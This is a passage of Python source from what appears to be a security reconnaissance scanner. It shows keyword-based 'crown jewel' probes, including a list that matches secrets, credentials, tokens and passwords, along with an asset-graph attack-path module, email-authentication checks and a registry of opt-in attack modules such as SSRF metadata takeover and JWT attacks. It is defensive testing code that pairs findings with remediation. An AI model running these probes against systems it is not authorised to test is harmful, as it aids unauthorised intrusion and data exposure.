            elif category == "api_gateway":
                detected = any(kw in body.lower() for kw in [
                    "swagger", "openapi", "api documentation", "endpoints",
                    "graphql", "rest api", "api gateway"
                ])
            elif category == "ci_cd":
                detected = any(kw in body.lower() for kw in [
                    "jenkins", "gitlab", "github", "bitbucket", "pipeline",
                    "build", "deploy", "artifact", "ci/cd"
                ])
            elif category == "secrets_management":
                detected = any(kw in body.lower() for kw in [
                    "vault", "secret", "credential", "key", "certificate",
                    "ssh", "tls", "token", "password"
                ])
            elif category == "internal_tools":
                detected = any(kw in body.lower() for kw in [
                    "debug", "actuator", "health", "metrics", "status",
                    "environment", "config", "internal"
                ])
            elif category == "customer_data":
                detected = any(kw in body.lower() for kw in [
                    "customer", "user", "account", "profile", "personal",
                    "pii", "gdpr", "export", "analytics"
                ])

        severity = "high" if detected else "info"
        confidence = 75 if detected else 50

        evidence.append(_ev(url, f"Crown jewel probe ({category})", body[:2000],
                            {"category": category, "path": path, "status": r.status_code, "detected": detected},
                            severity, confidence))

        if detected:
            cwe = "200"
            remediation = {
                "admin_panel": "Restrict admin panel access. Use VPN/SSH tunnel. Implement MFA.",
                "payment_system": "Ensure payment endpoints use proper auth. PCI DSS compliance.",
                "database_exposure": "Never expose database admin tools publicly. Use VPN/bastion.",
                "api_gateway": "Secure API gateway with auth. Rate limit. Monitor access.",
                "ci_cd": "Restrict CI/CD access. Use private networks. Audit permissions.",
                "secrets_management": "Never expose secrets management. Use vault with auth.",
                "internal_tools": "Restrict internal tools. Use authentication and network isolation.",
                "customer_data": "Protect customer data. Implement access controls. GDPR compliance.",
            }

            findings.append(_finding(
                f"Crown jewel exposed: {category.replace('_', ' ').title()}",
                f"High-value {category.replace('_', ' ')} accessible at {url}",
                "critical" if category in ("database_exposure", "secrets_management", "customer_data") else "high",
                85, url, cwe,
                remediation.get(category, "Restrict access to high-value assets."),
                ["https://cwe.mitre.org/data/definitions/200.html"],
                len(evidence) - 1))


class AssetGraphChecks(_Base):
    """Opt-in: Build and analyze asset relationship graph."""

    rules = []

    async def run(self, ctx, client):
        if not _risky_enabled("ASSET_GRAPH"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_ASSET_GRAPH=1"})

        try:
            from ..platform.graph import AssetGraphBuilder, AssetGraphAnalyzer, AssetGraphExporter
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "graph module not available"})

        # Build the graph
        builder = AssetGraphBuilder(ctx.db, ctx.program_id)
        graph = builder.build()

        # Analyze the graph
        analyzer = AssetGraphAnalyzer(graph)
        summary = analyzer.export_summary()

        # Export to multiple formats
        exporter = AssetGraphExporter(graph)
        exports = {
            "json": exporter.to_json(),
            "graphml": exporter.to_graphml(),
            "dot": exporter.to_dot(),
            "cytoscape": exporter.to_cytoscape(),
            "mermaid": exporter.to_mermaid(),
            "markdown": exporter.to_markdown(),
        }

        evidence, findings = [], []

        # Record graph metrics as evidence
        metrics = summary.get("metrics", {})
        evidence.append(_ev(
            ctx.asset, "Asset relationship graph built",
            json.dumps(metrics, indent=2)[:4000],
            metrics, "info", 60, "graph"))

        # Check for exposed crown jewels
        exposed_jewels = summary.get("crown_jewels", {}).get("exposed", 0)
        if exposed_jewels > 0:
            findings.append(_finding(
                "Crown jewels exposed in attack graph",
                f"{exposed_jewels} high-value assets are reachable from findings.",
                "critical", 90, ctx.asset, "200",
                "Review attack paths to crown jewels. Implement network segmentation.",
                ["https://cwe.mitre.org/data/definitions/200.html"],
                len(evidence) - 1))

        # Check for credential reuse
        cred_reuse = summary.get("credentials", {}).get("reuse_pairs", 0)
        if cred_reuse > 0:
            findings.append(_finding(
                "Credential reuse detected",
                f"{cred_reuse} pairs of credentials appear to be reused across assets.",
                "high", 80, ctx.asset, "798",
                "Enforce unique credentials per asset. Implement password rotation.",
                ["https://cwe.mitre.org/data/definitions/798.html"],
                len(evidence) - 1))

        # Check for high-risk assets
        high_risk_count = len(summary.get("high_risk_assets", []))
        if high_risk_count > 0:
            findings.append(_finding(
                "High criticality assets identified",
                f"{high_risk_count} assets have criticality >= 4.",
                "medium", 70, ctx.asset, "200",
                "Prioritize hardening of high-criticality assets.",
                ["https://cwe.mitre.org/data/definitions/200.html"],
                len(evidence) - 1))

        # Check for attack paths
        attack_paths = summary.get("attack_paths", {}).get("total", 0)
        if attack_paths > 0:
            top_path = summary.get("attack_paths", {}).get("top_paths", [])
            if top_path:
                best = top_path[0]
                findings.append(_finding(
                    "Attack paths to crown jewels found",
                    f"Found {attack_paths} attack paths. Top path: {best.get('length', 0)} steps, score {best.get('score', 0):.1f}",
                    "high", 85, ctx.asset, "200",
                    "Review and break attack paths. Implement defense in depth.",
                    ["https://cwe.mitre.org/data/definitions/200.html"],
                    len(evidence) - 1))

        return ModuleOutput(status="completed", score=30 if findings else 0,
                            details={
                                "nodes": metrics.get("nodes", 0),
                                "edges": metrics.get("edges", 0),
                                "findings": len(findings),
                                "exports": list(exports.keys()),
                            },
                            evidence=evidence, findings=findings)


class DnsEmailChecks(_Base):
    """Passive: score missing/weak email authentication (SPF/DMARC/DKIM)."""

    rules = []

    async def run(self, ctx, client):
        targets = [t["value"] for t in
                   ctx.db.list_targets(ctx.program_id, limit=500)]
        dns = ctx.db.list_dns_for_targets(targets, limit=5000)
        by_host: dict[str, dict[str, list[str]]] = {}
        for r in dns:
            host = str(r.get("asset_value") or "")
            rtype = str(r.get("record_type") or "")
            value = str(r.get("value") or "")
            by_host.setdefault(host, {}).setdefault(rtype, []).append(value)
        evidence, findings = [], []
        for host, types in by_host.items():
            for rtype, (marker, severity, cwe, remediation, refs) in \
                    _EMAIL_REQUIRED.items():
                values = types.get(rtype, [])
                present = any(marker.lower() in " ".join(values).lower()
                              for _ in [0])
                if present:
                    continue
                evidence.append(_ev(
                    host, f"missing {rtype}", host,
                    {"record_type": rtype}, severity, 65, "email"))
                findings.append(_finding(
                    f"Missing {rtype} for {host}",
                    f"No {rtype} record was detected for {host}.", severity, 60,
                    host, cwe, remediation, refs,
                    len(evidence) - 1))
        return ModuleOutput(status="completed", score=10 if findings else 0,
                            details={"hosts": len(by_host)},
                            evidence=evidence, findings=findings)


MODULES = [
    SecurityModule("openapi-ingest", "OpenAPI/Swagger ingestion", "1.0", [],
                   ["http"], "information-disclosure", ["subdomain"],
                   OpenApiIngestChecks()),
    SecurityModule("content-discovery", "Backup/source content discovery", "1.0",
                   [], ["http"], "misconfiguration", ["subdomain"],
                   ContentDiscoveryChecks()),
    SecurityModule("cms-pack", "CMS/framework exposure pack", "1.0", [], ["http"],
                   "misconfiguration", ["subdomain"], CmsPackChecks()),
    SecurityModule("pii-sweep", "PII / secret sweep (offline)", "1.0", [],
                   ["http"], "information-disclosure", ["subdomain"],
                   PiiSweepChecks()),
    SecurityModule("takeover-enrich", "Dangling-CNAME enrichment", "1.0", [],
                   ["http"], "takeover", ["subdomain"], TakeoverEnrichChecks()),
    SecurityModule("takeover-verify", "Takeover verification (opt-in)", "1.0", [],
                   ["http"], "takeover", ["subdomain"], TakeoverVerifyChecks()),
    SecurityModule("jwt-attacks", "JWT weak-secret / header attacks", "1.0", [],
                   ["http"], "cryptography", ["subdomain"], JwtAttackChecks()),
    SecurityModule("ssrf-depth", "SSRF metadata depth (opt-in)", "1.0", [],
                   ["http"], "injection", ["subdomain"], SsrfDepthChecks()),
    SecurityModule("dns-deep", "DNS AXFR (opt-in)", "1.0", [], ["dns"],
                   "misconfiguration", ["subdomain"], DnsDeepChecks()),
    SecurityModule("dns-email", "Email auth depth (SPF/DMARC/DKIM)", "1.0", [],
                   ["dns"], "misconfiguration", ["subdomain"], DnsEmailChecks()),
    SecurityModule("storage-probe", "Cloud storage exposure (opt-in)", "1.0", [],
                    ["http"], "misconfiguration", ["subdomain"],
                    StorageProbeChecks()),
    SecurityModule("storage-takeover", "Cloud storage takeover (opt-in)", "1.0", [],
                    ["http"], "takeover", ["subdomain"],
                    StorageTakeoverChecks()),
    SecurityModule("deserialization", "Deserialization gadget chains (opt-in)", "1.0", [],
                    ["http"], "injection", ["subdomain"],
                    DeserializationChecks()),
    SecurityModule("oauth-attacks", "OAuth/OIDC flaw detection (opt-in)", "1.0", [],
                    ["http"], "authentication", ["subdomain"],
                    OAuthAttackChecks()),
    SecurityModule("graphql-schema", "GraphQL schema enumeration & introspection (opt-in)", "1.0", [],
                    ["http"], "information-disclosure", ["subdomain"],
                    GraphQLSchemaChecks()),
    SecurityModule("api-testing", "OpenAPI/Swagger endpoint security testing (opt-in)", "1.0", [],
                    ["http"], "authorization", ["subdomain"],
                    ApiTestingChecks()),
    SecurityModule("api-bola", "BOLA & property-level auth testing (opt-in)", "1.0", [],
                    ["http"], "authorization", ["subdomain"],
                    ApiBolaChecks()),
    SecurityModule("cloud-native", "Kubernetes/Docker/Registry exposure (opt-in)", "1.0", [],
                    ["http"], "misconfiguration", ["subdomain"],
                    CloudNativeChecks()),
    SecurityModule("crown-jewel", "High-value asset identification (opt-in)", "1.0", [],
                    ["http"], "information-disclosure", ["subdomain"],
                    CrownJewelChecks()),
    SecurityModule("asset-graph", "Asset relationship graph (opt-in)", "1.0", [],
                    ["http"], "information-disclosure", ["subdomain"],
                    AssetGraphChecks()),
    SecurityModule("biz-logic", "Business logic tampering (opt-in)", "1.0", [],
                   ["http"], "business-logic", ["subdomain"], BizLogicChecks()),
    SecurityModule("ssrf-metadata", "Cloud metadata SSRF takeover (opt-in)", "1.0", [],
                   ["http"], "injection", ["subdomain"], SsrfMetadataChecks()),
]